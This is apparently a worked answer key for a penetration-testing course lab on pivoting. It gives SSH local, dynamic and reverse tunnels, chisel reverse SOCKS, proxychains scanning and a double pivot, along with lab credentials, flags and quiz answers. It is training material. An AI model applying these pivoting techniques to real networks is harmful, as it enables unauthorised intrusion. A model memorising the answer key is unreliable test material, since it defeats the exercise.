# Answers: Advanced Tunneling

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 15 · Level 200 (OSCP)

Worked solutions for `lab/`. Commands are run **inside the Kali container**
(`docker exec -it pen200-m15-kali bash`) unless a prompt comment says otherwise. Your flag strings
will match the values baked into `docker-compose.yml`:

- internal flag (`webint`, `http://10.10.10.20/`): `FLAG{pivot_reached_the_internal_segment}`
- backend flag (`backend`, `http://10.20.20.20/`): `FLAG{double_pivot_to_the_backend_complete}`

Add `-o StrictHostKeyChecking=accept-new` to the first `ssh` to each host to avoid the interactive
host-key prompt. Run tunnels with `-N -f` to background them, or keep each in its own terminal.

---

## Exercise 1 — Prove the segmentation

Look at your own position first:

```bash
ip -brief addr
# eth0  ... 172.30.0.10/24          <- you are only on the dmz
ip route
# default via ...                   (Docker's dmz gateway)
# 172.30.0.0/24 dev eth0 ...        <- the ONLY subnet you can route to
# (no entry for 10.10.10.0/24 or 10.20.20.0/24)
```

Probe the pivot (reachable) vs. the internal host (not):

```bash
# pivot: a FAST result. SSH is open, so this actually connects:
nc -vz -w3 172.30.0.20 22
# 172.30.0.20 (172.30.0.20:22) open

# internal host: HANGS until the timeout -> no route, not "service down":
curl -s --max-time 5 http://10.10.10.20/ ; echo "rc=$?"
# rc=28   (28 = operation timed out)
```

**Interpretation.** A refused/open result comes back immediately because the packet reached a host
that answered. A *timeout* means the SYN went nowhere — Kali has no route to `10.10.10.0/24`
(confirmed by `ip route`). The pivot is dual-homed (`172.30.0.20` on the dmz, `10.10.10.10` on the
internal net), so it is the host that can bridge you in.

**Success:** you have shown reachable pivot + unreachable internal, and named the pivot as the bridge.

---

## Exercise 2 — Local port forward (`-L`)

```bash
ssh -N -f -L 8080:10.10.10.20:80 operator@172.30.0.20 -o StrictHostKeyChecking=accept-new
# password: operator123

curl http://127.0.0.1:8080/
```

Expected:

```html
<h1>Acme Internal Intranet</h1>
<p>Only hosts on 10.10.10.0/24 can reach this page.</p>
<p>Internal flag: <code>FLAG{pivot_reached_the_internal_segment}</code></p>
```

**Reasoning.** `-L 8080:10.10.10.20:80` tells the pivot's `sshd`: "when Kali's `127.0.0.1:8080`
receives a connection, open a socket to `10.10.10.20:80` **from here** and splice them." The
destination `10.10.10.20` is resolved and connected **from the pivot's perspective**, which is why it
works even though Kali has no route to it. `-N` means "no shell, just the tunnel"; `-f` backgrounds
it.

Tear this one down before later exercises so ports are free:

```bash
pkill -f 'ssh -N -f -L 8080'    # or: pkill ssh
```

---

## Exercise 3 — Dynamic SOCKS (`-D`) + proxychains

Stand up the SOCKS proxy (the default `/etc/proxychains4.conf` already points at `127.0.0.1:1080`):

```bash
ssh -N -f -D 1080 operator@172.30.0.20
ss -tlnp | grep 1080                      # confirm the SOCKS listener on Kali
```

Enumerate the internal host **through** the proxy, then read the flag:

```bash
proxychains nmap -sT -Pn -p 22,80,443 10.10.10.20
# ...
# 22/tcp open  ssh
# 80/tcp open  http

proxychains curl http://10.10.10.20/
# ... FLAG{pivot_reached_the_internal_segment}
```

**Why `-sT -Pn` are mandatory.** A SOCKS proxy relays **TCP connections**, not raw packets. `nmap`'s
default SYN scan (`-sS`) crafts raw packets and cannot traverse SOCKS, so you must use the TCP
**connect** scan (`-sT`), which uses the OS `connect()` that proxychains can hook. `-Pn` skips host
discovery (ICMP/ARP ping is also raw and meaningless through the proxy); without it nmap may declare
the host down and never scan it. Keep the port list short — connect scans through a tunnel are slow.

`proxy_dns` in the config resolves names on the far side; here we used an IP, so DNS did not matter.

Leave this proxy up if you want, or:

```bash
pkill -f 'ssh -N -f -D 1080'
```

---

## Exercise 4 — Reverse tunnel (`-R`)

Start an SSH server on Kali and make sure the `kali` account can log in:

```bash
service ssh start
ss -tlnp | grep ':22'          # sshd now listening on Kali
```

Now open an outbound SSH **from the pivot back to Kali**, carrying a reverse forward. The cleanest way
is to drive it through your existing pivot access with a single command:

```bash
ssh operator@172.30.0.20 \
  'ssh -N -f -R 9090:10.10.10.20:80 kali@172.30.0.10 -o StrictHostKeyChecking=accept-new'
# inner password: kali
```

(Equivalently: `ssh operator@172.30.0.20`, then on the pivot run the inner `ssh -R ...`.)

Read the internal flag from **your own** localhost:

```bash
curl http://127.0.0.1:9090/
# ... FLAG{pivot_reached_the_internal_segment}
```

**Reasoning / why not `-L`.** The `-R 9090:10.10.10.20:80` was requested by the pivot and opens the
listener on **Kali** (`9090`); traffic is carried *back down* the pivot's outbound SSH connection and
delivered to `10.10.10.20:80` from the pivot. If inbound to the pivot were truly blocked, `-L` is
impossible — `-L` requires *you* to initiate SSH *to* the pivot, which the firewall would drop. `-R`
only needs the pivot's **outbound** connection to you, which egress-only firewalls typically allow.

Modern OpenSSH can also do reverse **dynamic** SOCKS: from the pivot, `ssh -N -R 1080 kali@172.30.0.10`
gives you a SOCKS proxy on Kali that exits from the pivot — the egress-only equivalent of Exercise 3.

```bash
pkill -f 'ssh -N -f -R 9090' 2>/dev/null; ssh operator@172.30.0.20 'pkill -f 9090' 2>/dev/null; true
```

---

## Exercise 5 — chisel reverse SOCKS

Run the chisel server on Kali (reverse mode lets clients request reverse tunnels):

```bash
chisel server --reverse --port 8000 &
```

From the pivot, run the chisel client with a reverse SOCKS request, connecting **out** to Kali:

```bash
ssh operator@172.30.0.20 \
  'chisel client 172.30.0.10:8000 R:1080:socks >/tmp/chisel.log 2>&1 &'
```

`R:1080:socks` means "open a SOCKS5 proxy on the **server** (Kali) `:1080`, with traffic exiting from
the client (pivot)." The default proxychains config already targets `127.0.0.1:1080`, so:

```bash
ss -tlnp | grep 1080                       # the chisel SOCKS listener on Kali
proxychains curl http://10.10.10.20/
# ... FLAG{pivot_reached_the_internal_segment}
```

**Confirm the direction.** On Kali, `ss -tnp | grep 8000` shows the pivot connected *to* you; the only
boundary-crossing connection is the pivot's outbound TCP to Kali:8000 — exactly the egress-only shape
from Exercise 4, but with no SSH involved on the data path. This is what you use when the foothold has
no SSH daemon but can execute a binary and reach out.

```bash
kill %1 2>/dev/null; ssh operator@172.30.0.20 'pkill chisel' 2>/dev/null; true
```

---

## Exercise 6 — Capstone: double pivot

The backend host `10.20.20.20` sits on a third network that **only `webint` can reach**. Every proxy
so far exits from the *pivot*, which has no route to `10.20.20.0/24`, so they all fail against the
backend:

```bash
# with a pivot-exit SOCKS still up, this hangs -> the pivot can't reach backend either:
proxychains curl -s --max-time 6 http://10.20.20.20/ ; echo "rc=$?"
# rc=... (timeout)
```

Chain a second hop so the SOCKS proxy exits from **webint**. `ProxyJump` runs the first hop
automatically:

```bash
ssh -J operator@172.30.0.20 -N -f -D 1081 svc@10.10.10.20 \
    -o StrictHostKeyChecking=accept-new
# operator password: operator123   (first hop)
# svc password:      servicepass   (second hop)
```

Point proxychains at the new SOCKS port (`1081`) — either edit `/etc/proxychains4.conf` or use a
throwaway config:

```bash
printf 'strict_chain\nproxy_dns\nquiet_mode\n[ProxyList]\nsocks5 127.0.0.1 1081\n' > /tmp/pc-backend.conf
proxychains4 -f /tmp/pc-backend.conf curl http://10.20.20.20/
```

Expected:

```html
<h1>Backend Inventory API</h1>
<p>You reached the deepest segment. This host has no route to the dmz.</p>
<p>Backend flag: <code>FLAG{double_pivot_to_the_backend_complete}</code></p>
```

**Reasoning.** Traffic path is `Kali(:1081 SOCKS) → pivot → webint → backend`. The SOCKS proxy's exit
point is `webint`, the only host that is on the backend network, so `connect(10.20.20.20:80)` succeeds
*there*. A single pivot could never reach the backend because its exit (the pivot host) has no
interface or route on `10.20.20.0/24`; segmentation forces a second hop.

**Alternative (nested `-D`)** — the pre-`ProxyJump` idiom, same result:

```bash
ssh -N -f -D 1080 operator@172.30.0.20                                  # SOCKS exits from pivot
proxychains ssh -N -f -D 1081 svc@10.10.10.20                           # 2nd SSH *through* the 1st
proxychains4 -f /tmp/pc-backend.conf curl http://10.20.20.20/           # via 1081 -> exits from webint
```

A chisel chain works too: chisel server on Kali, reverse SOCKS from the pivot, then run a second
chisel client *on webint* (reached through the first proxy) to stack another SOCKS hop.

Tear down:

```bash
pkill ssh 2>/dev/null; true
```

---

## Self-check quiz

1. From Kali, `curl http://10.10.10.20/` hangs for the full timeout while `curl http://172.30.0.20/`
   fails instantly with "connection refused." What does each outcome tell you?
2. You know exactly one internal service you want (a web admin panel on `10.10.10.20:8443`) and you
   have SSH to the pivot. Which forwarding mode is the right first choice, and what is the command?
3. Why does `nmap -sS` fail through a SOCKS proxy, and what two flags make nmap usable through one?
4. The firewall blocks all inbound to your foothold but allows it to connect out on 443. Local or
   remote forward? Which host runs the SSH *server*?
5. In `ssh -L 8080:10.10.10.20:80 operator@pivot`, which host resolves and connects to `10.10.10.20`,
   and why does that matter?
6. What problem does `chisel` (or Neo-reGeorg) solve that plain `ssh -L` does not?
7. Why can a *single* pivot never reach a host that is only on a third network behind the internal
   host, and what do you do about it?
8. Name three host- or network-level signals a defender could use to detect the tunnels you built in
   this lab.
9. When would you choose DNS tunneling over an SSH or chisel tunnel, and what is the main cost?
10. What is the purpose of `proxy_dns` in a proxychains config, and when does it matter?

### Answers

1. The instant "connection refused" means the packet **reached** `172.30.0.20` and a host actively
   rejected it (you have a route; nothing is listening on that port). The hang/timeout to
   `10.10.10.20` means the SYN went nowhere — **no route** to that network. The first needs no pivot;
   the second does.
2. **Local forward (`-L`)** — you want one known service and you can reach the pivot inbound:
   `ssh -N -L 8443:10.10.10.20:8443 operator@172.30.0.20`, then browse `https://127.0.0.1:8443/`.
3. `-sS` sends hand-crafted raw SYN packets; SOCKS relays only full TCP **connections**, not raw
   packets, so the SYN scan never traverses it. Use `-sT` (TCP connect scan, which uses `connect()`
   that proxychains hooks) and `-Pn` (skip raw-packet host discovery).
4. **Remote/reverse forward (`-R`)**. The pivot connects outbound to an SSH **server running on your
   Kali box**; the reverse forward then exposes the internal service on your localhost. `-L` is
   impossible because it needs inbound to the pivot.
5. The **pivot** resolves and connects to `10.10.10.20` (the forward's destination is interpreted on
   the SSH-server side). It matters because `10.10.10.20` is unreachable/meaningless from Kali but
   routable from the pivot — that asymmetry is the entire point of the tunnel.
6. It tunnels over a single outbound HTTP/WebSocket connection, so it works when you have **no SSH
   daemon** on the foothold and/or when only web egress is permitted — and it can traverse HTTP
   proxies. `ssh -L` needs SSH connectivity in a direction the firewall may not allow.
7. Because every tunnel exits onto the network from its **terminating host**; a single pivot exits
   from the pivot, which has no interface/route on the third network. You add a **second hop**
   (`ProxyJump`/nested `-D`/stacked chisel) so the proxy exits from a host that *is* on that third
   network.
8. Any three of: long-lived/high-volume flows in NetFlow/Zeek `conn.log`; SSH with forwarding flags
   or SSH *from* a server to the internet; a server making unexpected outbound connections
   (reverse-tunnel callback); new listeners/binaries on the host (`ss -tlnp`, `chisel`); abnormal DNS
   volume/entropy for DNS tunneling; repetitive POSTs to one URL for web-shell tunnels.
9. When egress is so restrictive that only DNS resolution leaves the network (direct outbound TCP is
   blocked). The cost is very **high latency and tiny throughput**, plus a noisy DNS signature — fine
   for C2 beacons or small transfers, poor for interactive shells or bulk data.
10. `proxy_dns` forces hostname resolution **through the tunnel** (on the far side) instead of via
    Kali's local resolver. It matters when you use internal **names** rather than IPs — otherwise the
    lookups fail and you leak internal hostnames to your own resolver.
